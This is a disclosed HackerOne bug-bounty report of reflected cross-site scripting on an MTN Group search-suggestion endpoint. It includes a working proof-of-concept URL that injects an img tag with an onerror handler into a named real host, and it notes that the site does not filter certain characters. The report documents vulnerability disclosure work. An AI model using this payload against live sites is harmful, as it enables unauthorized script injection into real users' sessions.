---
title: "XSS at http://nextapps.mtnonline.com/search/suggest/q/{xss payload}"
type: raw-vuln-report
source: hackerone
program: mtn_group
platform_id: "1244722"
url: https://hackerone.com/reports/1244722
severity: medium
state: closed
published: 2022-05-01
submitted: 2021-06-25
fetched_at: 2026-11-04
immutable: true
---

# XSS at http://nextapps.mtnonline.com/search/suggest/q/{xss payload}

## Report Details
- **Report ID**: 1244722
- **URL**: https://hackerone.com/reports/1244722
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2021-06-25T23:32:43.751Z
- **Disclosed**: 2022-05-01T21:20:59.255Z

## Reporter
- **Username**: homosec
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: mtn_group

## Vulnerability Information
PoC
```
http://nextapps.mtnonline.com/search/suggest/q/xss<img%20src=x%20onerror=alert()>1337
```
Symbols <'/"> are no filtered that alloweds to inject HTML code. Response has content-type: text/html
{F1353600}

## Impact

XSS at nextapps.mtnonline.com

## Attachments
- mtn.xss.2.png
